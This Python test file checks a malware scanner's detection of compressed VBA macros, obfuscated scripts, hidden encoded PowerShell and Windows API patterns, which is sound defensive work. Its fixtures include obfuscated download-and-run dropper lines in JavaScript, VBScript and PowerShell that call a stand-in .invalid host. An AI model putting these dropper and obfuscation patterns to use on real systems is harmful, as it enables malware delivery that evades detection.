# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Findings T1-T4 of the detection test of 1.1.0: macro source is stored compressed, scripts assemble their command
words at run time, a few program checks knew one spelling of a Windows function, and Defender was not asked about a
program-named file of no known type. Every fixture is inert text built here: addresses are under the reserved
.invalid name, the "encoded commands" decode to a harmless Write-Output line, nothing is run and Defender is a fake."""
import base64
import os
import struct
import unittest
import zipfile
from unittest import mock

from tests import _env
import engine as E

SETTINGS = {'defender': False, 'online': False}
URL = 'http://files.example.invalid/update.exe'
ENC = base64.b64encode('Write-Output "this is only a test line, nothing else"'.encode('utf-16-le')).decode()
LEVELS = ['low', 'medium', 'high', 'critical']


def write(path, data):
    with open(path, 'wb') as f:
        f.write(data if isinstance(data, bytes) else data.encode())
    return path


def scan(name, data, folder=None):
    d = _env.work_dir(folder or 'dis-' + name.replace('.', '-'))
    return list(E.scan_files([write(os.path.join(d, name), data)], SETTINGS))[0]


def why(r):
    return ' | '.join(t for _, t, _ in r['reasons'])


def at_least(r, level):
    return LEVELS.index(r['level']) >= LEVELS.index(level)


# ------------------------------------------------------------------------------------------------ VBA storage
def ovba_compress(data):
    """MS-OVBA compression as Office writes it (greedy longest match), for building fixtures."""
    out = bytearray(b'\x01')
    for cs in range(0, len(data), 4096):
        ch = data[cs:cs + 4096]
        body, i = bytearray(), 0
        while i < len(ch):
            fpos, flag = len(body), 0
            body.append(0)
            for bit in range(8):
                if i >= len(ch):
                    break
                bc = max((i - 1).bit_length(), 4) if i > 0 else 4
                maxlen, maxoff = (0xFFFF >> bc) + 3, 1 << (16 - bc)
                best_l = best_o = 0
                for k in range(i - 1, max(-1, i - maxoff - 1), -1):
                    n = 0
                    while n < maxlen and i + n < len(ch) and ch[k + n] == ch[i + n]:
                        n += 1
                    if n > best_l:
                        best_l, best_o = n, i - k
                if best_l >= 3:
                    body += struct.pack('<H', ((best_o - 1) << (16 - bc)) | (best_l - 3))
                    flag |= 1 << bit
                    i += best_l
                else:
                    body.append(ch[i])
                    i += 1
            body[fpos] = flag
        out += struct.pack('<H', (len(body) - 1) | 0x3000 | 0x8000) + body
    return bytes(out)


def office_file(module):
    """The parts of an Office file a byte-level reader sees: the container's first bytes, the stream names, and one
    compressed VBA module. Not openable in Word."""
    u16 = lambda s: s.encode('utf-16-le')
    names = b''.join(u16(n).ljust(64, b'\0') for n in ('Root Entry', 'Macros', 'VBA', '_VBA_PROJECT', 'dir', 'ThisDocument'))
    head = bytes.fromhex('d0cf11e0a1b11ae1') + b'\0' * 16 + struct.pack('<HHHH', 0x3E, 3, 0xFFFE, 9)
    return head.ljust(512, b'\0') + names.ljust(1024, b'\0') + b'\x33' * 700 + ovba_compress(module.encode('latin1')).ljust(4096, b'\0')


MACRO = ('Attribute VB_Name = "ThisDocument"\r\nAttribute VB_Base = "1Normal.ThisDocument"\r\n'
         'Private Sub Document_Open()\r\n    Dim sh As Object\r\n    Set sh = CreateObject("WScript.Shell")\r\n'
         '    sh.Run "notepad.exe", 0, False\r\nEnd Sub\r\n')
PLAIN_MACRO = ('Attribute VB_Name = "Module1"\r\nSub FormatReport()\r\n    Dim total As Long\r\n'
               '    total = Range("B2").Value + Range("B3").Value\r\n    Range("B4").Value = total\r\nEnd Sub\r\n')


class MacroSource(unittest.TestCase):
    def test_fixture_really_hides_the_words(self):
        raw = office_file(MACRO).lower()
        self.assertNotIn(b'document_open', raw)                  # stored as "Document" pointer + "_Open"
        self.assertNotIn(b'wscript.shell', raw)

    def test_decompression_gives_back_the_source(self):
        for text in (MACRO, PLAIN_MACRO, 'Attribute VB_Name = "M"\r\n' + 'x = x + 1\r\n' * 2000):
            data = text.encode('latin1')
            self.assertEqual(E.vba_decompress(ovba_compress(data), 0), data)
        self.assertEqual(E.vba_source(office_file(MACRO)), MACRO.lower())

    def test_macro_that_runs_on_open_and_starts_a_program_is_flagged(self):
        r = scan('letter.doc', office_file(MACRO))
        self.assertIn('macro runs by itself when opened', why(r))
        self.assertTrue(at_least(r, 'high'), (r['score'], why(r)))

    def test_same_macro_inside_a_docm(self):
        d = _env.work_dir('dis-docm')
        p = os.path.join(d, 'letter.docm')
        with zipfile.ZipFile(p, 'w') as z:
            z.writestr('[Content_Types].xml', '<Types/>')
            z.writestr('word/document.xml', '<w:document/>')
            z.writestr('word/vbaProject.bin', office_file(MACRO))
        r = list(E.scan_files([p], SETTINGS))[0]
        self.assertIn('macro runs by itself when opened', why(r))

    def test_ordinary_macro_stays_low(self):
        r = scan('report.xls', office_file(PLAIN_MACRO))
        self.assertNotIn('runs by itself', why(r))
        self.assertFalse(any(t.startswith('macro: ') for _, t, _ in r['reasons']), why(r))
        self.assertLess(r['score'], 30)                          # as before: "has macros" and "not signed", no more

    def test_damaged_containers_do_not_raise_or_run_away(self):
        good = ovba_compress(MACRO.encode('latin1'))
        for bad in (good[:20], good[:3] + b'\xff' * 40, b'\x01\xff\xbf\x00Attribut' + b'\xff' * 5000,
                    b'\x01\x02\xb0\x00Attribut\x01\xff\xff', b'\x01'):
            E.vba_decompress(bad, 0)
            E.vba_source(bad * 3)
        many = (good + b'\0' * 8) * 400
        self.assertLessEqual(E.vba_source(many).count('attribute vb_name'), 300)


# ------------------------------------------------------------------------------------------------ string building
def chop(s, n=2):
    return "'" + "'+'".join(s[i:i + n] for i in range(0, len(s), n)) + "'"


JS_PLAIN = ('var x = new ActiveXObject("MSXML2.XMLHTTP");\r\nx.open("GET", "%s", false);\r\nx.send();\r\n'
            'var s = new ActiveXObject("ADODB.Stream");\r\ns.Open(); s.Write(x.responseBody); s.SaveToFile("u.exe", 2);\r\n'
            'new ActiveXObject("WScript.Shell").Run("u.exe", 0);\r\n' % URL)
JS_CHOPPED = ('var x = new ActiveXObject(%s);\r\nx.open(%s, %s, false);\r\nx.send();\r\n'
              'var s = new ActiveXObject(%s);\r\ns.Open(); s.Write(x.responseBody); s.SaveToFile(%s, 2);\r\n'
              'new ActiveXObject(%s).Run(%s, 0);\r\n'
              % tuple(chop(x) for x in ('MSXML2.XMLHTTP', 'GET', URL, 'ADODB.Stream', 'u.exe', 'WScript.Shell', 'u.exe')))
VBS_CHR = ('Set o = CreateObject(%s)\r\no.Run %s, 0, False\r\n' % tuple(
    ' & '.join('Chr(%d)' % ord(c) for c in s)
    for s in ('WScript.Shell', 'powershell -w hidden iwr %s -outfile u.exe; start-process u.exe' % URL)))
PS_CHARS = ('$a = ' + '+'.join('[char]%d' % ord(c) for c in "(New-Object Net.WebClient).DownloadString('%s')" % URL)
            + "\r\n& ($env:ComSpec[4,15,25]-join'') $a\r\n")
PS_TICKS = ('$w = New-Object Net.WebClient\r\n$d = $w."Dow`nl`oa`dSt`ri`ng"(\'%s\')\r\n&("{1}{0}" -f \'EX\',\'I\') $d\r\n' % URL)


class StringBuilding(unittest.TestCase):
    def test_rewrites(self):
        u = E.unbuild_strings
        self.assertIn('msxml2.xmlhttp', u("'ms'+'xm'+'l2' + '.x'+'mlh'+'ttp'"))
        self.assertIn('wscript.shell', u(' & '.join('chr(%d)' % ord(c) for c in 'wscript.shell')))
        self.assertIn('iex', u('+'.join('[char]%d' % ord(c) for c in 'iex')))
        self.assertIn('iex', u("[char[]](105,101,120)-join''"))
        self.assertIn('iex', u("&(\"{1}{0}\" -f 'ex','i') $d"))
        self.assertIn(' iex ', u("& ($env:comspec[4,15,25]-join'') $a"))
        self.assertIn('downloadstring', u('dow`nl`oa`dst`ri`ng'))
        self.assertIn('eval', u('string.fromcharcode(101,118,97,108)'))
        self.assertEqual(u('{9}' + "'{0}{5}' -f 'a'"), '{9}' + "'{0}{5}' -f 'a'")      # an index with no argument

    def test_plain_dropper_is_still_caught(self):
        self.assertTrue(at_least(scan('a.js', JS_PLAIN), 'high'))

    def test_chopped_javascript(self):
        r = scan('b.js', JS_CHOPPED)
        self.assertTrue(at_least(r, 'high'), (r['score'], why(r)))

    def test_chopped_javascript_in_a_zip(self):
        d = _env.work_dir('dis-zipjs')
        p = os.path.join(d, 'invoice.zip')
        with zipfile.ZipFile(p, 'w') as z:
            z.writestr('invoice.js', JS_CHOPPED)
        r = list(E.scan_files([p], SETTINGS))[0]
        self.assertTrue(at_least(r, 'medium'), (r['score'], why(r)))

    def test_chr_built_vbscript(self):
        r = scan('c.vbs', VBS_CHR)
        self.assertTrue(at_least(r, 'high'), (r['score'], why(r)))

    def test_character_code_powershell(self):
        r = scan('d.ps1', PS_CHARS)
        self.assertTrue(at_least(r, 'medium'), (r['score'], why(r)))
        self.assertIn('downloads something from the internet and runs it', why(r))

    def test_backticks_and_format_operator(self):
        r = scan('e.ps1', PS_TICKS)
        self.assertTrue(at_least(r, 'medium'), (r['score'], why(r)))
        self.assertIn('downloads something from the internet and runs it', why(r))

    def test_texts_joined_here_and_there_in_a_library(self):
        part = 'x = "first half of a message " +\r\n    "and the second";\r\n'
        self.assertNotIn('chopped', why(scan('lib.js', (part + 'function f(a) { return a; }\r\n' * 60) * 70)))
        self.assertIn('chopped', why(scan('odd.js', part * 70)))
        self.assertIn('chopped', why(scan('odd.js', 'function f(a) { return a; }\r\n' * 9000 + part * 70)))      # (padding does not hide it)

    def test_line_breaks_are_no_backtick_tricks(self):
        for text in ('$text += "Name`r`nVersion"\r\n' * 30, '# see Nullable`1 and Dictionary`2\r\n' * 30):
            self.assertNotIn('backtick', why(scan('ok.ps1', text)), text[:30])
        self.assertIn('backtick', why(scan('odd.ps1', '$a = G`et-Da`te\r\n' * 15)))

    def test_ordinary_string_joining_is_not_disguise(self):
        js = ('function label(u) {\r\n  return "Hello, " + u.first + " " + u.last + "!";\r\n}\r\n'
              'var path = base + "/" + "img" + "/" + name + ".png";\r\n') * 8
        self.assertNotIn('disguise', why(scan('ok.js', js)))
        ps = ('$name = "report-" + (Get-Date -Format yyyyMMdd) + ".csv"\r\n'
              '$msg = "{0} rows written to {1}" -f $rows.Count, $name\r\nWrite-Output $msg\r\n')
        self.assertEqual(scan('ok.ps1', ps)['reasons'], [])
        vbs = 'MsgBox "Total: " & total & Chr(13) & Chr(10) & "Done"\r\n' * 5
        self.assertNotIn('disguise', why(scan('ok.vbs', vbs)))
        self.assertEqual(scan('ok.vbs', vbs)['level'], 'low')


# ------------------------------------------------------------------------------------------------ T3, T4
class EncodedPowerShell(unittest.TestCase):
    def test_hidden_and_encoded_alone_is_a_warning(self):
        for line in ('powershell -w hidden -enc ' + ENC, 'powershell.exe -NoP -EncodedCommand ' + ENC + ' -WindowStyle Hidden',
                     'pwsh /w 1 /e "' + ENC + '"'):
            r = scan('s.ps1', line + '\r\n', 'dis-enc')
            self.assertTrue(at_least(r, 'medium'), (line[:40], r['score'], why(r)))

    def test_encoded_but_visible_is_not_raised(self):
        r = scan('v.ps1', 'powershell -enc ' + ENC + '\r\n')
        self.assertNotIn('cannot be read', why(r))

    def test_installer_custom_action(self):
        head = bytes.fromhex('d0cf11e0a1b11ae1') + b'\0' * 504
        bad = head + b'CustomAction\0' + ('powershell.exe -w hidden -enc ' + ENC).encode() + b'\0' * 600
        r = scan('setup.msi', bad)
        self.assertIn('hidden with an encoded command', why(r))
        self.assertTrue(at_least(r, 'medium'), (r['score'], why(r)))
        ok = head + b'CustomAction\0powershell.exe -ExecutionPolicy Bypass -File "[INSTALLDIR]post-install.ps1"' + b'\0' * 600
        self.assertNotIn('hidden with an encoded command', why(scan('ok.msi', ok)))


class ApiNames(unittest.TestCase):
    def rule(self, text):
        return next(names for pts, t, names, need in E.API_RULES if text in t)

    def hits(self, text, funcs):
        funcs = {f.lower() for f in funcs}
        anyform = funcs | {f[:-1] for f in funcs if len(f) > 6 and f[-1] in 'aw'}
        return len(anyform & self.rule(text))

    def test_rules_name_each_function_once_without_its_a_or_w(self):
        for pts, text, names, need in E.API_RULES:
            for n in names:
                self.assertFalse(n[:-1] in names and n[-1] in 'aw', n)

    def test_both_spellings_count(self):
        for suffix in ('A', 'W'):
            self.assertEqual(self.hits('privileges', ['AdjustTokenPrivileges', 'LookupPrivilegeValue' + suffix,
                                                      'OpenProcessToken', 'DuplicateTokenEx']), 4, suffix)
            self.assertEqual(self.hits('ransomware', ['CryptEncrypt', 'BCryptEncrypt', 'FindFirstFile' + suffix,
                                                      'FindNextFile' + suffix, 'MoveFileEx' + suffix]), 5, suffix)

    def test_having_both_spellings_does_not_count_twice(self):
        self.assertEqual(self.hits('ransomware', ['FindFirstFileA', 'FindFirstFileW', 'FindNextFileA', 'FindNextFileW',
                                                  'MoveFileExA', 'MoveFileExW']), 3)

    def test_the_program_reader_uses_the_same_matching(self):
        import inspect
        self.assertIn('anyform & names', inspect.getsource(E))


class DefenderGate(unittest.TestCase):
    def asked(self, name, data, count):
        d = _env.work_dir('dis-gate-' + name.replace('.', '-'))
        paths = [write(os.path.join(d, name), data)] + [write(os.path.join(d, f'note{i}.txt'), f'note {i}\r\n') for i in range(count - 1)]
        seen = []
        with mock.patch.object(E, 'defender_scan_cached', side_effect=lambda p: (seen.append(os.path.basename(p)), ('clean', []))[1]):
            list(E.scan_files(paths, {'defender': True, 'online': False}, total=len(paths)))
        return seen

    def test_program_named_file_of_no_known_type_is_shown_to_defender(self):
        self.assertEqual(self.asked('tool.com', 'plain text in a file named like a program\r\n', 12), ['tool.com'])

    def test_ordinary_files_in_a_big_folder_are_still_not_sent(self):
        self.assertEqual(self.asked('readme.md', 'hello\r\n', 12), [])


if __name__ == '__main__':
    unittest.main()
